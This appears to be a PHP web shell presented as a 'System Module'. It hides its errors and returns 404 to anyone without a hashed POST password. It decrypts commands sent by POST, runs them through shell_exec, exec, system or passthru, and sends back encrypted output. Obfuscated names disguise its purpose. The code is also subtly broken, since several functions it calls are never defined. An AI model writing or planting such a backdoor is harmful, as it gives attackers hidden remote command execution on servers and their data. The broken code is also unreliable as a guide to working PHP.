<?php
// System Module
@error_reporting(0);
@ini_set('display_errors', 0);

if (false) { $_hbeh1i = "unused"; }
$_hbeh1i = null;

function _lbms($_hbeh1i, $sGMOvtLFpTd) {
    $_kg6oxx1u4r = '';
    $sGMOvtLFpTd = str_repeat($sGMOvtLFpTd, ceil(strlen($_hbeh1i)/strlen($sGMOvtLFpTd)));
    for ($i=0; $i<strlen($_hbeh1i); $i++) {
        $_kg6oxx1u4r .= chr(ord($_hbeh1i[$i]) ^ ord($sGMOvtLFpTd[$i]));
    }
    return $_kg6oxx1u4r;
}

function _jprfun($k73hc2j536, $eE3iJXq) {
    $_hbeh1i = @$_POST[$k73hc2j536];
    if (empty($_hbeh1i)) return false;

    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $_kg6oxx1u4r = explode(':', $_hbeh1i, 4);
    if (count($_kg6oxx1u4r) != 4) return false;

    $method = $_kg6oxx1u4r[0];
    $yoqcg = base64_decode($_kg6oxx1u4r[1]);
    $zkcim = base64_decode($_kg6oxx1u4r[2]);
    $yxldao = base64_decode($_kg6oxx1u4r[3]);

    // Derive key from password
    $sGMOvtLFpTd = hash_pbkdf2('sha256', $eE3iJXq, $yoqcg, 100000, 32, true);

    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $_kg6oxx1u4r = @openssl_decrypt($yxldao, 'aes-256-gcm', $sGMOvtLFpTd, OPENSSL_RAW_DATA, $yoqcg, $zkcim);
    } else {
        // XOR fallback
        $_kg6oxx1u4r = _kawxm($yxldao, $sGMOvtLFpTd);
    }

    return $_kg6oxx1u4r;
}

function _aowh($_hbeh1i, $eE3iJXq) {
    // Generate nonce
    $yoqcg = random_bytes(12);

    // Derive key
    $sGMOvtLFpTd = hash_pbkdf2('sha256', $eE3iJXq, $yoqcg, 100000, 32, true);

    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $yxldao = @openssl_encrypt($_hbeh1i, 'aes-256-gcm', $sGMOvtLFpTd, OPENSSL_RAW_DATA, $yoqcg, $zkcim);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $yxldao = _yjefcgb($_hbeh1i, $sGMOvtLFpTd);
        $zkcim = str_repeat("\x00", 16);
        $method = 'xor';
    }

    // Return encoded packet
    return $method . ':' . base64_encode($yoqcg) . ':' . base64_encode($zkcim) . ':' . base64_encode($yxldao);
}

// Main handler
$xwkna = base64_decode("MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==");
if (!isset($_POST['eE3iJXq']) || hash('sha256', $_POST['eE3iJXq']) !== $xwkna) {
    http_response_code(404);
    die();
}

if (false) { $_hbeh1i = "unused"; }
$ok4akjk1vT9r = rand(1, 9999);

// Decrypt incoming command
$k73hc2j536 = _pbqpwgky('k73hc2j536', $_POST['eE3iJXq']);
if ($k73hc2j536 === false) {
    http_response_code(400);
    die();
}

// Execute command
$_kg6oxx1u4r = '';
if (function_exists('shell_exec')) {
    $_kg6oxx1u4r = @shell_exec($k73hc2j536);
} elseif (function_exists('exec')) {
    @exec($k73hc2j536, $_hbeh1i);
    $_kg6oxx1u4r = implode("\n", $_hbeh1i);
} elseif (function_exists('system')) {
    ob_start();
    @system($k73hc2j536);
    $_kg6oxx1u4r = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($k73hc2j536);
    $_kg6oxx1u4r = ob_get_clean();
}

// Encrypt and return result
echo _ufark($_kg6oxx1u4r, $_POST['eE3iJXq']);
?>